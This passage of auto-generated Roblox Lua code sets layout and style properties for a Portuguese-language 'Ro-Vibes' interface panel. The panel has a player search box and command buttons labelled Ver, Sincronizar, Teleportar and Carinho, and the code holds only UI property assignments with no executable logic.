Converted["_Titulo8"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo8"].BorderSizePixel = 0
Converted["_Titulo8"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo8"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo8"].AutoLocalize = false
Converted["_Titulo8"].Name = "Titulo"
Converted["_Titulo8"].Parent = Converted["_CmdPumpkin"]

Converted["_UITextSizeConstraint19"].MaxTextSize = 17
Converted["_UITextSizeConstraint19"].Parent = Converted["_Titulo8"]

Converted["_Atalho3"].Font = Enum.Font.FredokaOne
Converted["_Atalho3"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho3"].PlaceholderText = "—"
Converted["_Atalho3"].Text = ""
Converted["_Atalho3"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho3"].TextScaled = true
Converted["_Atalho3"].TextSize = 15
Converted["_Atalho3"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho3"].TextWrapped = true
Converted["_Atalho3"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho3"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho3"].BorderSizePixel = 0
Converted["_Atalho3"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho3"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho3"].ZIndex = 3
Converted["_Atalho3"].AutoLocalize = false
Converted["_Atalho3"].Name = "Atalho"
Converted["_Atalho3"].Parent = Converted["_CmdPumpkin"]

Converted["_UICorner17"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner17"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner17"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner17"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner17"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner17"].Parent = Converted["_Atalho3"]

Converted["_UITextSizeConstraint20"].MaxTextSize = 16
Converted["_UITextSizeConstraint20"].Parent = Converted["_Atalho3"]

Converted["_UIStroke6"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke6"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke6"].Parent = Converted["_CmdPumpkin"]

Converted["_Favoritar3"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar3"].Text = "?"
Converted["_Favoritar3"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar3"].TextScaled = true
Converted["_Favoritar3"].TextWrapped = true
Converted["_Favoritar3"].BackgroundTransparency = 1
Converted["_Favoritar3"].BorderSizePixel = 0
Converted["_Favoritar3"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar3"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar3"].ZIndex = 4
Converted["_Favoritar3"].AutoLocalize = false
Converted["_Favoritar3"].Name = "Favoritar"
Converted["_Favoritar3"].Parent = Converted["_CmdPumpkin"]

Converted["_Limite18"].MaxTextSize = 24
Converted["_Limite18"].Name = "Limite"
Converted["_Limite18"].Parent = Converted["_Favoritar3"]

Converted["_Executar3"].Name = "Executar"
Converted["_Executar3"].Parent = Converted["_CmdPumpkin"]

Converted["_UIListLayout"].Padding = UDim.new(0.0219999999, 0)
Converted["_UIListLayout"].HorizontalAlignment = Enum.HorizontalAlignment.Center
Converted["_UIListLayout"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIListLayout"].Parent = Converted["_Jogos"]

Converted["_Titulo9"].Font = Enum.Font.FredokaOne
Converted["_Titulo9"].Text = "Ro-Vibes"
Converted["_Titulo9"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo9"].TextScaled = true
Converted["_Titulo9"].TextSize = 14
Converted["_Titulo9"].TextWrapped = true
Converted["_Titulo9"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo9"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo9"].BackgroundTransparency = 1
Converted["_Titulo9"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo9"].BorderSizePixel = 0
Converted["_Titulo9"].LayoutOrder = 1
Converted["_Titulo9"].Size = UDim2.new(1, 0, 0.0900000036, 0)
Converted["_Titulo9"].Name = "Titulo"
Converted["_Titulo9"].Parent = Converted["_Jogos"]

Converted["_UITextSizeConstraint21"].MaxTextSize = 21
Converted["_UITextSizeConstraint21"].Parent = Converted["_Titulo9"]

Converted["_Jogadores"].BackgroundColor3 = Color3.fromRGB(170.0000050663948, 170.0000050663948, 170.0000050663948)
Converted["_Jogadores"].BackgroundTransparency = 0.800000011920929
Converted["_Jogadores"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Jogadores"].BorderSizePixel = 0
Converted["_Jogadores"].Position = UDim2.new(0.31099999, 0, 0.167999998, 0)
Converted["_Jogadores"].Size = UDim2.new(0.675999999, 0, 0.809000015, 0)
Converted["_Jogadores"].Visible = false
Converted["_Jogadores"].Name = "Jogadores"
Converted["_Jogadores"].Parent = Converted["_mainFrame"]

Converted["_BuscarJogador"].ClearTextOnFocus = false
Converted["_BuscarJogador"].Font = Enum.Font.FredokaOne
Converted["_BuscarJogador"].PlaceholderColor3 = Color3.fromRGB(255, 255, 255)
Converted["_BuscarJogador"].PlaceholderText = "?? Procurar jogador"
Converted["_BuscarJogador"].Text = ""
Converted["_BuscarJogador"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_BuscarJogador"].TextScaled = true
Converted["_BuscarJogador"].TextSize = 20
Converted["_BuscarJogador"].TextWrapped = true
Converted["_BuscarJogador"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_BuscarJogador"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_BuscarJogador"].BorderSizePixel = 0
Converted["_BuscarJogador"].Position = UDim2.new(0.0219999999, 0, 0.335999995, 0)
Converted["_BuscarJogador"].Size = UDim2.new(0.95599997, 0, 0.101999998, 0)
Converted["_BuscarJogador"].Name = "BuscarJogador"
Converted["_BuscarJogador"].Parent = Converted["_Jogadores"]

Converted["_UITextSizeConstraint22"].MaxTextSize = 17
Converted["_UITextSizeConstraint22"].Parent = Converted["_BuscarJogador"]

Converted["_UICorner18"].BottomLeftRadius = UDim.new(0, 9)
Converted["_UICorner18"].BottomRightRadius = UDim.new(0, 9)
Converted["_UICorner18"].CornerRadius = UDim.new(0, 9)
Converted["_UICorner18"].TopLeftRadius = UDim.new(0, 9)
Converted["_UICorner18"].TopRightRadius = UDim.new(0, 9)
Converted["_UICorner18"].Parent = Converted["_BuscarJogador"]

Converted["_UICorner19"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner19"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner19"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner19"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner19"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner19"].Parent = Converted["_Jogadores"]

Converted["_Lista1"].ScrollBarImageColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Lista1"].ScrollBarThickness = 4
Converted["_Lista1"].Active = true
Converted["_Lista1"].BackgroundColor3 = Color3.fromRGB(68.00000354647636, 68.00000354647636, 68.00000354647636)
Converted["_Lista1"].BackgroundTransparency = 1
Converted["_Lista1"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Lista1"].BorderSizePixel = 0
Converted["_Lista1"].Position = UDim2.new(0.0120000001, 0, 0.456, 0)
Converted["_Lista1"].Size = UDim2.new(0.976000011, 0, 0.529999971, 0)
Converted["_Lista1"].Name = "Lista"
Converted["_Lista1"].Parent = Converted["_Jogadores"]

Converted["_Banner"].Font = Enum.Font.SourceSans
Converted["_Banner"].Text = ""
Converted["_Banner"].TextColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Banner"].TextSize = 14
Converted["_Banner"].BackgroundColor3 = Color3.fromRGB(53.00000064074993, 61.00000016391277, 84.00000259280205)
Converted["_Banner"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Banner"].BorderSizePixel = 0
Converted["_Banner"].Position = UDim2.new(0.142633975, 0, 0.0773087442, 0)
Converted["_Banner"].Size = UDim2.new(0.476359338, 0, 0.0681671277, 0)
Converted["_Banner"].Visible = false
Converted["_Banner"].Name = "Banner"
Converted["_Banner"].Parent = Converted["_Lista1"]

Converted["_UICorner20"].BottomLeftRadius = UDim.new(0, 9)
Converted["_UICorner20"].BottomRightRadius = UDim.new(0, 9)
Converted["_UICorner20"].CornerRadius = UDim.new(0, 9)
Converted["_UICorner20"].TopLeftRadius = UDim.new(0, 9)
Converted["_UICorner20"].TopRightRadius = UDim.new(0, 9)
Converted["_UICorner20"].Parent = Converted["_Banner"]

Converted["_UIPadding3"].PaddingBottom = UDim.new(0, 10)
Converted["_UIPadding3"].PaddingLeft = UDim.new(0, 10)
Converted["_UIPadding3"].PaddingRight = UDim.new(0, 10)
Converted["_UIPadding3"].PaddingTop = UDim.new(0, 10)
Converted["_UIPadding3"].Parent = Converted["_Lista1"]

Converted["_UIGridLayout2"].CellPadding = UDim2.new(0.0199999996, 0, 0.00999999978, 0)
Converted["_UIGridLayout2"].CellSize = UDim2.new(0.49000001, 0, 0.0700000003, 0)
Converted["_UIGridLayout2"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIGridLayout2"].Parent = Converted["_Lista1"]

Converted["_Comandos"].AutomaticCanvasSize = Enum.AutomaticSize.Y
Converted["_Comandos"].CanvasSize = UDim2.new(0, 0, 0, 0)
Converted["_Comandos"].ScrollBarImageColor3 = Color3.fromRGB(161.0000056028366, 167.00000524520874, 187.00000405311584)
Converted["_Comandos"].ScrollBarImageTransparency = 0.15000000596046448
Converted["_Comandos"].ScrollBarThickness = 5
Converted["_Comandos"].ScrollingDirection = Enum.ScrollingDirection.Y
Converted["_Comandos"].VerticalScrollBarInset = Enum.ScrollBarInset.Always
Converted["_Comandos"].Active = true
Converted["_Comandos"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Comandos"].BackgroundTransparency = 1
Converted["_Comandos"].BorderSizePixel = 0
Converted["_Comandos"].Position = UDim2.new(0.0219999999, 0, 0.0219999999, 0)
Converted["_Comandos"].Size = UDim2.new(0.95599997, 0, 0.289000005, 0)
Converted["_Comandos"].Name = "Comandos"
Converted["_Comandos"].Parent = Converted["_Jogadores"]

Converted["_CmdVer"].Font = Enum.Font.FredokaOne
Converted["_CmdVer"].Text = ""
Converted["_CmdVer"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdVer"].TextScaled = true
Converted["_CmdVer"].TextSize = 20
Converted["_CmdVer"].TextWrapped = true
Converted["_CmdVer"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_CmdVer"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdVer"].BorderColor3 = Color3.fromRGB(140.00000685453415, 140.00000685453415, 160.00000566244125)
Converted["_CmdVer"].BorderSizePixel = 0
Converted["_CmdVer"].LayoutOrder = 1
Converted["_CmdVer"].Position = UDim2.new(1.14738882, 0, 0.593997657, 0)
Converted["_CmdVer"].Size = UDim2.new(0.287284046, 0, 0.17749913, 0)
Converted["_CmdVer"].Name = "CmdVer"
Converted["_CmdVer"].Parent = Converted["_Comandos"]

Converted["_UICorner21"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner21"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner21"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner21"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner21"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner21"].Parent = Converted["_CmdVer"]

Converted["_UITextSizeConstraint23"].MaxTextSize = 20
Converted["_UITextSizeConstraint23"].Parent = Converted["_CmdVer"]

Converted["_UIStroke7"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke7"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke7"].Parent = Converted["_CmdVer"]

Converted["_Titulo10"].Font = Enum.Font.FredokaOne
Converted["_Titulo10"].Text = "Ver"
Converted["_Titulo10"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo10"].TextScaled = true
Converted["_Titulo10"].TextWrapped = true
Converted["_Titulo10"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo10"].BackgroundTransparency = 1
Converted["_Titulo10"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo10"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo10"].AutoLocalize = false
Converted["_Titulo10"].Name = "Titulo"
Converted["_Titulo10"].Parent = Converted["_CmdVer"]

Converted["_UITextSizeConstraint24"].MaxTextSize = 17
Converted["_UITextSizeConstraint24"].Parent = Converted["_Titulo10"]

Converted["_Atalho4"].Font = Enum.Font.FredokaOne
Converted["_Atalho4"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho4"].PlaceholderText = "—"
Converted["_Atalho4"].Text = ""
Converted["_Atalho4"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho4"].TextScaled = true
Converted["_Atalho4"].TextWrapped = true
Converted["_Atalho4"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho4"].BorderSizePixel = 0
Converted["_Atalho4"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho4"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho4"].ZIndex = 3
Converted["_Atalho4"].AutoLocalize = false
Converted["_Atalho4"].Name = "Atalho"
Converted["_Atalho4"].Parent = Converted["_CmdVer"]

Converted["_UITextSizeConstraint25"].MaxTextSize = 16
Converted["_UITextSizeConstraint25"].Parent = Converted["_Atalho4"]

Converted["_UICorner22"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner22"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner22"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner22"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner22"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner22"].Parent = Converted["_Atalho4"]

Converted["_Favoritar4"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar4"].Text = "?"
Converted["_Favoritar4"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar4"].TextScaled = true
Converted["_Favoritar4"].TextWrapped = true
Converted["_Favoritar4"].BackgroundTransparency = 1
Converted["_Favoritar4"].BorderSizePixel = 0
Converted["_Favoritar4"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar4"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar4"].ZIndex = 4
Converted["_Favoritar4"].AutoLocalize = false
Converted["_Favoritar4"].Name = "Favoritar"
Converted["_Favoritar4"].Parent = Converted["_CmdVer"]

Converted["_Limite19"].MaxTextSize = 24
Converted["_Limite19"].Name = "Limite"
Converted["_Limite19"].Parent = Converted["_Favoritar4"]

Converted["_Executar4"].Name = "Executar"
Converted["_Executar4"].Parent = Converted["_CmdVer"]

Converted["_CmdSincronizar"].Font = Enum.Font.FredokaOne
Converted["_CmdSincronizar"].Text = ""
Converted["_CmdSincronizar"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdSincronizar"].TextScaled = true
Converted["_CmdSincronizar"].TextSize = 10
Converted["_CmdSincronizar"].TextWrapped = true
Converted["_CmdSincronizar"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_CmdSincronizar"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdSincronizar"].BorderColor3 = Color3.fromRGB(140.00000685453415, 140.00000685453415, 160.00000566244125)
Converted["_CmdSincronizar"].BorderSizePixel = 0
Converted["_CmdSincronizar"].LayoutOrder = 2
Converted["_CmdSincronizar"].Position = UDim2.new(1.18295968, 0, 0.755136311, 0)
Converted["_CmdSincronizar"].Size = UDim2.new(0.287284046, 0, 0.17749913, 0)
Converted["_CmdSincronizar"].Name = "CmdSincronizar"
Converted["_CmdSincronizar"].Parent = Converted["_Comandos"]

Converted["_UICorner23"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner23"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner23"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner23"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner23"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner23"].Parent = Converted["_CmdSincronizar"]

Converted["_UITextSizeConstraint26"].MaxTextSize = 20
Converted["_UITextSizeConstraint26"].Parent = Converted["_CmdSincronizar"]

Converted["_UIStroke8"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke8"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke8"].Parent = Converted["_CmdSincronizar"]

Converted["_Titulo11"].Font = Enum.Font.FredokaOne
Converted["_Titulo11"].Text = "Sincronizar"
Converted["_Titulo11"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo11"].TextScaled = true
Converted["_Titulo11"].TextWrapped = true
Converted["_Titulo11"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo11"].BackgroundTransparency = 1
Converted["_Titulo11"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo11"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo11"].AutoLocalize = false
Converted["_Titulo11"].Name = "Titulo"
Converted["_Titulo11"].Parent = Converted["_CmdSincronizar"]

Converted["_UITextSizeConstraint27"].MaxTextSize = 17
Converted["_UITextSizeConstraint27"].Parent = Converted["_Titulo11"]

Converted["_Atalho5"].Font = Enum.Font.FredokaOne
Converted["_Atalho5"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho5"].PlaceholderText = "—"
Converted["_Atalho5"].Text = ""
Converted["_Atalho5"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho5"].TextScaled = true
Converted["_Atalho5"].TextWrapped = true
Converted["_Atalho5"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho5"].BorderSizePixel = 0
Converted["_Atalho5"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho5"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho5"].ZIndex = 3
Converted["_Atalho5"].AutoLocalize = false
Converted["_Atalho5"].Name = "Atalho"
Converted["_Atalho5"].Parent = Converted["_CmdSincronizar"]

Converted["_UITextSizeConstraint28"].MaxTextSize = 16
Converted["_UITextSizeConstraint28"].Parent = Converted["_Atalho5"]

Converted["_UICorner24"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner24"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner24"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner24"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner24"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner24"].Parent = Converted["_Atalho5"]

Converted["_Favoritar5"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar5"].Text = "?"
Converted["_Favoritar5"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar5"].TextScaled = true
Converted["_Favoritar5"].TextWrapped = true
Converted["_Favoritar5"].BackgroundTransparency = 1
Converted["_Favoritar5"].BorderSizePixel = 0
Converted["_Favoritar5"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar5"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar5"].ZIndex = 4
Converted["_Favoritar5"].AutoLocalize = false
Converted["_Favoritar5"].Name = "Favoritar"
Converted["_Favoritar5"].Parent = Converted["_CmdSincronizar"]

Converted["_Limite20"].MaxTextSize = 24
Converted["_Limite20"].Name = "Limite"
Converted["_Limite20"].Parent = Converted["_Favoritar5"]

Converted["_Executar5"].Name = "Executar"
Converted["_Executar5"].Parent = Converted["_CmdSincronizar"]

Converted["_CmdTeleportar"].Font = Enum.Font.FredokaOne
Converted["_CmdTeleportar"].Text = ""
Converted["_CmdTeleportar"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdTeleportar"].TextScaled = true
Converted["_CmdTeleportar"].TextSize = 20
Converted["_CmdTeleportar"].TextWrapped = true
Converted["_CmdTeleportar"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_CmdTeleportar"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdTeleportar"].BorderColor3 = Color3.fromRGB(140.00000685453415, 140.00000685453415, 160.00000566244125)
Converted["_CmdTeleportar"].BorderSizePixel = 0
Converted["_CmdTeleportar"].LayoutOrder = 3
Converted["_CmdTeleportar"].Position = UDim2.new(1.14738882, 0, 0.875990391, 0)
Converted["_CmdTeleportar"].Size = UDim2.new(0.287284046, 0, 0.17749913, 0)
Converted["_CmdTeleportar"].Name = "CmdTeleportar"
Converted["_CmdTeleportar"].Parent = Converted["_Comandos"]

Converted["_UICorner25"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner25"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner25"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner25"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner25"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner25"].Parent = Converted["_CmdTeleportar"]

Converted["_UITextSizeConstraint29"].MaxTextSize = 20
Converted["_UITextSizeConstraint29"].Parent = Converted["_CmdTeleportar"]

Converted["_UIStroke9"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke9"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke9"].Parent = Converted["_CmdTeleportar"]

Converted["_Titulo12"].Font = Enum.Font.FredokaOne
Converted["_Titulo12"].Text = "Teleportar"
Converted["_Titulo12"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo12"].TextScaled = true
Converted["_Titulo12"].TextWrapped = true
Converted["_Titulo12"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo12"].BackgroundTransparency = 1
Converted["_Titulo12"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo12"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo12"].AutoLocalize = false
Converted["_Titulo12"].Name = "Titulo"
Converted["_Titulo12"].Parent = Converted["_CmdTeleportar"]

Converted["_UITextSizeConstraint30"].MaxTextSize = 17
Converted["_UITextSizeConstraint30"].Parent = Converted["_Titulo12"]

Converted["_Atalho6"].Font = Enum.Font.FredokaOne
Converted["_Atalho6"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho6"].PlaceholderText = "—"
Converted["_Atalho6"].Text = ""
Converted["_Atalho6"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho6"].TextScaled = true
Converted["_Atalho6"].TextWrapped = true
Converted["_Atalho6"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho6"].BorderSizePixel = 0
Converted["_Atalho6"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho6"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho6"].ZIndex = 3
Converted["_Atalho6"].AutoLocalize = false
Converted["_Atalho6"].Name = "Atalho"
Converted["_Atalho6"].Parent = Converted["_CmdTeleportar"]

Converted["_UITextSizeConstraint31"].MaxTextSize = 16
Converted["_UITextSizeConstraint31"].Parent = Converted["_Atalho6"]

Converted["_UICorner26"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner26"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner26"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner26"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner26"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner26"].Parent = Converted["_Atalho6"]

Converted["_Favoritar6"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar6"].Text = "?"
Converted["_Favoritar6"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar6"].TextScaled = true
Converted["_Favoritar6"].TextWrapped = true
Converted["_Favoritar6"].BackgroundTransparency = 1
Converted["_Favoritar6"].BorderSizePixel = 0
Converted["_Favoritar6"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar6"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar6"].ZIndex = 4
Converted["_Favoritar6"].AutoLocalize = false
Converted["_Favoritar6"].Name = "Favoritar"
Converted["_Favoritar6"].Parent = Converted["_CmdTeleportar"]

Converted["_Limite21"].MaxTextSize = 24
Converted["_Limite21"].Name = "Limite"
Converted["_Limite21"].Parent = Converted["_Favoritar6"]

Converted["_Executar6"].Name = "Executar"
Converted["_Executar6"].Parent = Converted["_CmdTeleportar"]

Converted["_UIGridLayout3"].CellPadding = UDim2.new(0.0219999999, 0, 0.0700000003, 0)
Converted["_UIGridLayout3"].CellSize = UDim2.new(0.486000001, 0, 0.460000008, 0)
Converted["_UIGridLayout3"].FillDirectionMaxCells = 2
Converted["_UIGridLayout3"].HorizontalAlignment = Enum.HorizontalAlignment.Center
Converted["_UIGridLayout3"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIGridLayout3"].Parent = Converted["_Comandos"]

Converted["_CmdCarinho"].Font = Enum.Font.FredokaOne
Converted["_CmdCarinho"].Text = ""
Converted["_CmdCarinho"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdCarinho"].TextScaled = true
Converted["_CmdCarinho"].TextSize = 20
Converted["_CmdCarinho"].TextWrapped = true
Converted["_CmdCarinho"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_CmdCarinho"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdCarinho"].BorderColor3 = Color3.fromRGB(140.00000685453415, 140.00000685453415, 160.00000566244125)
Converted["_CmdCarinho"].BorderSizePixel = 0
Converted["_CmdCarinho"].LayoutOrder = 4
Converted["_CmdCarinho"].Position = UDim2.new(1.14738882, 0, 0.593997657, 0)
Converted["_CmdCarinho"].Size = UDim2.new(0.287284046, 0, 0.17749913, 0)
Converted["_CmdCarinho"].Name = "CmdCarinho"
Converted["_CmdCarinho"].Parent = Converted["_Comandos"]

Converted["_UICorner27"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner27"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner27"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner27"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner27"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner27"].Parent = Converted["_CmdCarinho"]

Converted["_UITextSizeConstraint32"].MaxTextSize = 20
Converted["_UITextSizeConstraint32"].Parent = Converted["_CmdCarinho"]

Converted["_UIStroke10"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke10"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke10"].Parent = Converted["_CmdCarinho"]

Converted["_Titulo13"].Font = Enum.Font.FredokaOne
Converted["_Titulo13"].Text = "Carinho"
Converted["_Titulo13"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo13"].TextScaled = true
Converted["_Titulo13"].TextWrapped = true
Converted["_Titulo13"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo13"].BackgroundTransparency = 1
Converted["_Titulo13"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo13"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo13"].AutoLocalize = false
Converted["_Titulo13"].Name = "Titulo"
Converted["_Titulo13"].Parent = Converted["_CmdCarinho"]

Converted["_UITextSizeConstraint33"].MaxTextSize = 17
Converted["_UITextSizeConstraint33"].Parent = Converted["_Titulo13"]

